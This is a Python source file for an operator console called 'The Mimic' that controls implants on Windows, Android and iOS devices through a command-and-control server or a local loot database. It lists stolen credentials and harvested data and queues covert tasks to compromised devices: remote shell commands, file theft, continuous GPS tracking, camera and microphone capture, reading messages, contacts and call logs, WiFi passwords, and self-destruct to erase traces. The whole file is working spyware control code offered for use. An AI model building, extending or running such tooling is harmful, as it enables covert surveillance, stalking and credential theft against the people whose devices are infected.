"""
The Mimic — Unified Operator Console
Cross-platform operator CLI for managing Windows, Android, and iOS implants.
GPS tracking, credential viewing, live location, tasking.

Usage:
  python mimic_unified_operator.py --server https://your-server:8443
  python mimic_unified_operator.py --local mimic_loot.db
"""
import os
import sys
import json
import time
import base64
import struct
import readline
from datetime import datetime

try:
    import urllib.request
    import urllib.parse
except ImportError:
    pass


# ============================================================
# OPCODES
# ============================================================

OPCODES = {
    # Shared
    "heartbeat":    0x01,
    "shell":        0x02,
    "read":         0x03,
    "write":        0x04,
    "config":       0x05,
    "force":        0x06,
    "destruct":     0x10,
    # Mobile
    "gps":          0x20,
    "gps_start":    0x21,
    "gps_stop":     0x22,
    "gps_history":  0x23,
    "geofence":     0x24,
    "camera":       0x25,
    "mic":          0x26,
    "contacts":     0x27,
    "messages":     0x28,
    "call_log":     0x29,
    "apps":         0x2A,
    "screenshot":   0x2B,
    "clipboard":    0x2C,
    "set_clipboard": 0x2D,
    "wifi":         0x2E,
    "nfc_relay":    0x2F,
    "reexploit":    0x30,
}


class ServerAPI:
    """Communicate with the C2 server."""

    def __init__(self, base_url):
        self.base_url = base_url.rstrip("/")

    def _request(self, path, data=None):
        url = f"{self.base_url}{path}"
        try:
            if data:
                payload = json.dumps(data).encode()
                req = urllib.request.Request(
                    url, data=payload,
                    headers={"Content-Type": "application/json"}
                )
            else:
                req = urllib.request.Request(url)

            import ssl
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE

            with urllib.request.urlopen(req, timeout=10, context=ctx) as resp:
                return json.loads(resp.read())
        except Exception as e:
            return {"error": str(e)}

    def get_implants(self):
        return self._request("/api/v1/implants")

    def get_stats(self):
        return self._request("/api/v1/stats")

    def get_location(self, session_id, limit=100):
        return self._request(f"/api/v1/location/{session_id}?limit={limit}")

    def get_credentials(self, session_id, cred_type=None):
        path = f"/api/v1/credentials/{session_id}"
        if cred_type:
            path += f"?type={cred_type}"
        return self._request(path)

    def queue_task(self, session_id, opcode, payload=""):
        return self._request("/api/v1/task", {
            "session_id": session_id,
            "opcode": opcode,
            "payload": payload,
        })


class LocalDB:
    """Direct database access (no server needed)."""

    def __init__(self, db_path):
        import sqlite3
        self.db_path = db_path
        self.conn = sqlite3.connect(db_path)
        self.conn.row_factory = sqlite3.Row

    def get_implants(self):
        c = self.conn.cursor()
        c.execute("SELECT * FROM implants ORDER BY last_seen DESC")
        return [dict(r) for r in c.fetchall()]

    def get_loot(self, session_id=None, loot_type=None, limit=50):
        c = self.conn.cursor()
        query = "SELECT id, session_id, timestamp, loot_type, length(data) as size, priority, platform FROM loot WHERE 1=1"
        params = []
        if session_id:
            query += " AND session_id = ?"
            params.append(session_id)
        if loot_type:
            query += " AND loot_type = ?"
            params.append(loot_type)
        query += " ORDER BY timestamp DESC LIMIT ?"
        params.append(limit)
        c.execute(query, params)
        return [dict(r) for r in c.fetchall()]

    def get_loot_data(self, loot_id):
        c = self.conn.cursor()
        c.execute("SELECT data FROM loot WHERE id = ?", (loot_id,))
        row = c.fetchone()
        return row["data"] if row else None

    def get_credentials(self, session_id=None, cred_type=None):
        c = self.conn.cursor()
        query = "SELECT * FROM credentials WHERE 1=1"
        params = []
        if session_id:
            query += " AND session_id = ?"
            params.append(session_id)
        if cred_type:
            query += " AND cred_type = ?"
            params.append(cred_type)
        query += " ORDER BY priority ASC, timestamp DESC LIMIT 500"
        c.execute(query, params)
        return [dict(r) for r in c.fetchall()]

    def get_locations(self, session_id, limit=100):
        c = self.conn.cursor()
        c.execute(
            "SELECT * FROM locations WHERE session_id = ? ORDER BY timestamp DESC LIMIT ?",
            (session_id, limit)
        )
        return [dict(r) for r in c.fetchall()]

    def queue_task(self, session_id, opcode, payload=b""):
        c = self.conn.cursor()
        c.execute(
            "INSERT INTO tasking (session_id, created, opcode, payload) VALUES (?,?,?,?)",
            (session_id, time.time(), opcode, payload if isinstance(payload, bytes) else payload.encode())
        )
        self.conn.commit()


# ============================================================
# OPERATOR CONSOLE
# ============================================================

class OperatorConsole:
    """Interactive operator console."""

    BANNER = """
    ╔══════════════════════════════════════════════╗
    ║       THE MIMIC — Operator Console           ║
    ║                                              ║
    ║   Windows + Android + iOS                    ║
    ║   Type 'help' for commands                   ║
    ║                                              ║
    ║   2026                                        ║
    ╚══════════════════════════════════════════════╝
    """

    def __init__(self, backend):
        self.backend = backend
        self.current_session = None
        self.current_platform = None

    def run(self):
        print(self.BANNER)

        while True:
            try:
                if self.current_session:
                    sid = self.current_session[:12]
                    prompt = f"\033[91mmimic\033[0m(\033[93m{sid}\033[0m)> "
                else:
                    prompt = "\033[91mmimic\033[0m> "

                line = input(prompt).strip()
                if not line:
                    continue

                parts = line.split(None, 1)
                cmd = parts[0].lower()
                args = parts[1] if len(parts) > 1 else ""

                handler = getattr(self, f"cmd_{cmd}", None)
                if handler:
                    handler(args)
                elif self.current_session:
                    # Unrecognized command while session selected -> shell
                    self.cmd_shell(line)
                else:
                    print(f"Unknown command: {cmd}. Type 'help' for commands.")

            except (KeyboardInterrupt, EOFError):
                print("\nExiting...")
                break
            except Exception as e:
                print(f"Error: {e}")

    def cmd_help(self, args):
        """Show help."""
        print("""
Navigation:
  implants              List all implants (all platforms)
  implants <platform>   List implants by platform (windows/android/ios)
  use <session_id>      Select an implant
  back                  Deselect current implant
  stats                 Server-wide statistics

Intelligence:
  loot [type]           List harvested data
  creds [type]          List credentials
  view <loot_id>        View loot contents
  export <id> <path>    Export loot to file
  gps                   Show current GPS location
  gps history [n]       Show last N GPS points
  gps track             Start continuous GPS tracking
  gps stop              Stop GPS tracking
  messages [n]          Get last N messages
  contacts              Get contacts
  calls [n]             Get call log
  apps                  List installed apps

Tasking:
  shell <command>       Execute shell command
  download <path>       Download file from target
  screenshot            Take screenshot
  clipboard             Get clipboard contents
  wifi                  Get WiFi networks/passwords
  camera [front|rear]   Capture photo
  mic <seconds>         Record audio

Control:
  geofence <json>       Set geofence
  destruct              Self-destruct (removes ALL artifacts)

Any unrecognized command while a session is selected = shell command.
        """)

    def cmd_implants(self, args):
        """List implants."""
        if isinstance(self.backend, LocalDB):
            implants = self.backend.get_implants()
        else:
            result = self.backend.get_implants()
            implants = result.get("implants", [])

        if args:
            implants = [i for i in implants if i.get("platform") == args]

        if not implants:
            print("No implants.")
            return

        print(f"\n{'Session':14s} {'Platform':10s} {'Status':8s} {'IP':16s} {'Type':12s} {'Last Seen':12s}")
        print("-" * 80)

        now = time.time()
        for imp in implants:
            sid = imp["session_id"][:12]
            platform = imp.get("platform", "?")
            last_seen = imp.get("last_seen", 0)
            age = now - last_seen if last_seen else 99999

            if age < 600:
                status = "\033[92mACTIVE\033[0m"
            elif age < 3600:
                status = "\033[93mSTALE\033[0m"
            else:
                status = "\033[91mDEAD\033[0m"

            ip = imp.get("ip_address", "?")[:16]
            mtype = imp.get("machine_type", "?")[:12]
            seen = datetime.fromtimestamp(last_seen).strftime("%H:%M:%S") if last_seen else "never"

            # Platform color
            pcolor = {"windows": "\033[94m", "android": "\033[92m",
                       "ios": "\033[91m"}.get(platform, "")
            print(f"{sid:14s} {pcolor}{platform:10s}\033[0m {status:20s} {ip:16s} {mtype:12s} {seen:12s}")

        print()

    def cmd_use(self, args):
        """Select an implant."""
        if not args:
            print("Usage: use <session_id>")
            return

        # Find matching session
        if isinstance(self.backend, LocalDB):
            implants = self.backend.get_implants()
        else:
            result = self.backend.get_implants()
            implants = result.get("implants", [])

        for imp in implants:
            if imp["session_id"].startswith(args):
                self.current_session = imp["session_id"]
                self.current_platform = imp.get("platform", "unknown")
                print(f"Selected: {self.current_session} ({self.current_platform})")
                return

        print(f"No implant matching '{args}'")

    def cmd_back(self, args):
        """Deselect current implant."""
        self.current_session = None
        self.current_platform = None

    def cmd_stats(self, args):
        """Show statistics."""
        if isinstance(self.backend, ServerAPI):
            stats = self.backend.get_stats()
        else:
            stats = {"note": "Use --server for full stats"}
        print(json.dumps(stats, indent=2))

    def cmd_loot(self, args):
        """List loot."""
        if isinstance(self.backend, LocalDB):
            loot = self.backend.get_loot(
                session_id=self.current_session,
                loot_type=args if args else None
            )
        else:
            loot = []

        if not loot:
            print("No loot.")
            return

        print(f"\n{'ID':6s} {'Time':10s} {'Type':20s} {'Size':10s} {'Priority':8s}")
        print("-" * 60)
        for item in loot:
            ts = datetime.fromtimestamp(item["timestamp"]).strftime("%H:%M:%S") if item.get("timestamp") else "?"
            size = item.get("size", 0)
            size_str = f"{size/1024:.1f}K" if size > 1024 else f"{size}B"
            print(f"{item['id']:<6d} {ts:10s} {item['loot_type']:20s} {size_str:10s} {item.get('priority', '?'):>8}")
        print()

    def cmd_creds(self, args):
        """List credentials."""
        if isinstance(self.backend, LocalDB):
            creds = self.backend.get_credentials(
                session_id=self.current_session,
                cred_type=args if args else None
            )
        elif isinstance(self.backend, ServerAPI) and self.current_session:
            result = self.backend.get_credentials(self.current_session, args)
            creds = result.get("credentials", [])
        else:
            print("Select a session first.")
            return

        if not creds:
            print("No credentials.")
            return

        print(f"\n{'Type':20s} {'Source':20s} {'Data':40s}")
        print("-" * 80)
        for cred in creds:
            data_str = str(cred.get("data", ""))[:40]
            print(f"{cred.get('cred_type', '?'):20s} {cred.get('source', '?'):20s} {data_str}")
        print()

    def cmd_view(self, args):
        """View loot data."""
        if not args:
            print("Usage: view <loot_id>")
            return
        try:
            loot_id = int(args)
        except ValueError:
            print("Invalid loot ID")
            return

        if isinstance(self.backend, LocalDB):
            data = self.backend.get_loot_data(loot_id)
            if data:
                try:
                    print(data.decode(errors="replace"))
                except Exception:
                    print(f"<binary data, {len(data)} bytes>")
            else:
                print("Loot not found.")

    def cmd_export(self, args):
        """Export loot to file."""
        parts = args.split(None, 1)
        if len(parts) < 2:
            print("Usage: export <loot_id> <path>")
            return
        try:
            loot_id = int(parts[0])
        except ValueError:
            print("Invalid loot ID")
            return

        if isinstance(self.backend, LocalDB):
            data = self.backend.get_loot_data(loot_id)
            if data:
                with open(parts[1], "wb") as f:
                    f.write(data)
                print(f"Exported {len(data)} bytes to {parts[1]}")
            else:
                print("Loot not found.")

    def cmd_gps(self, args):
        """GPS commands."""
        if not self.current_session:
            print("Select a session first.")
            return

        if not args or args == "current":
            self._task(OPCODES["gps"], "")
            print("GPS query queued.")

        elif args.startswith("history"):
            parts = args.split()
            n = int(parts[1]) if len(parts) > 1 else 100
            if isinstance(self.backend, LocalDB):
                locs = self.backend.get_locations(self.current_session, limit=n)
                for loc in locs:
                    ts = datetime.fromtimestamp(loc["timestamp"]).strftime("%Y-%m-%d %H:%M:%S")
                    print(f"  {ts}  {loc['latitude']:.6f}, {loc['longitude']:.6f}  "
                          f"acc={loc.get('accuracy', '?')}m  src={loc.get('source', '?')}")
            elif isinstance(self.backend, ServerAPI):
                result = self.backend.get_location(self.current_session, limit=n)
                for loc in result.get("history", []):
                    ts = datetime.fromtimestamp(loc["timestamp"]).strftime("%Y-%m-%d %H:%M:%S")
                    print(f"  {ts}  {loc['latitude']:.6f}, {loc['longitude']:.6f}")

        elif args == "track":
            self._task(OPCODES["gps_start"], "30")
            print("Continuous GPS tracking started (30s interval).")

        elif args == "stop":
            self._task(OPCODES["gps_stop"], "")
            print("GPS tracking stopped.")

    def cmd_shell(self, args):
        """Execute shell command."""
        if not self.current_session:
            print("Select a session first.")
            return
        self._task(OPCODES["shell"], args)
        print(f"Shell command queued: {args}")

    def cmd_download(self, args):
        self._task(OPCODES["read"], args)
        print(f"Download queued: {args}")

    def cmd_screenshot(self, args):
        self._task(OPCODES["screenshot"], "")
        print("Screenshot queued.")

    def cmd_clipboard(self, args):
        self._task(OPCODES["clipboard"], "")
        print("Clipboard query queued.")

    def cmd_contacts(self, args):
        self._task(OPCODES["contacts"], "")
        print("Contacts query queued.")

    def cmd_messages(self, args):
        n = args if args else "100"
        self._task(OPCODES["messages"], n)
        print(f"Messages query queued (last {n}).")

    def cmd_calls(self, args):
        n = args if args else "100"
        self._task(OPCODES["call_log"], n)
        print(f"Call log query queued (last {n}).")

    def cmd_apps(self, args):
        self._task(OPCODES["apps"], "")
        print("App list query queued.")

    def cmd_wifi(self, args):
        self._task(OPCODES["wifi"], "")
        print("WiFi query queued.")

    def cmd_camera(self, args):
        self._task(OPCODES["camera"], args or "rear")
        print(f"Camera capture queued ({args or 'rear'}).")

    def cmd_mic(self, args):
        self._task(OPCODES["mic"], args or "10")
        print(f"Mic recording queued ({args or '10'}s).")

    def cmd_geofence(self, args):
        self._task(OPCODES["geofence"], args)
        print("Geofence set queued.")

    def cmd_destruct(self, args):
        if not self.current_session:
            print("Select a session first.")
            return
        confirm = input("CONFIRM SELF-DESTRUCT (type 'yes'): ")
        if confirm.lower() == "yes":
            self._task(OPCODES["destruct"], "")
            print("Self-destruct command queued.")
            self.current_session = None
            self.current_platform = None
        else:
            print("Cancelled.")

    def _task(self, opcode, payload):
        """Queue a task for current session."""
        if not self.current_session:
            print("Select a session first.")
            return

        if isinstance(self.backend, LocalDB):
            self.backend.queue_task(
                self.current_session, opcode,
                payload.encode() if isinstance(payload, str) else payload
            )
        elif isinstance(self.backend, ServerAPI):
            self.backend.queue_task(self.current_session, opcode, payload)


# ============================================================
# ENTRY POINT
# ============================================================

def main():
    import argparse
    parser = argparse.ArgumentParser(description="The Mimic — Operator Console")
    parser.add_argument("--server", help="C2 server URL (https://host:port)")
    parser.add_argument("--local", help="Local database path")
    args = parser.parse_args()

    if args.server:
        backend = ServerAPI(args.server)
    elif args.local:
        backend = LocalDB(args.local)
    else:
        # Default: look for local DB
        if os.path.exists("mimic_loot.db"):
            backend = LocalDB("mimic_loot.db")
        else:
            print("Usage: --server https://host:port OR --local mimic_loot.db")
            sys.exit(1)

    console = OperatorConsole(backend)
    console.run()


if __name__ == "__main__":
    main()
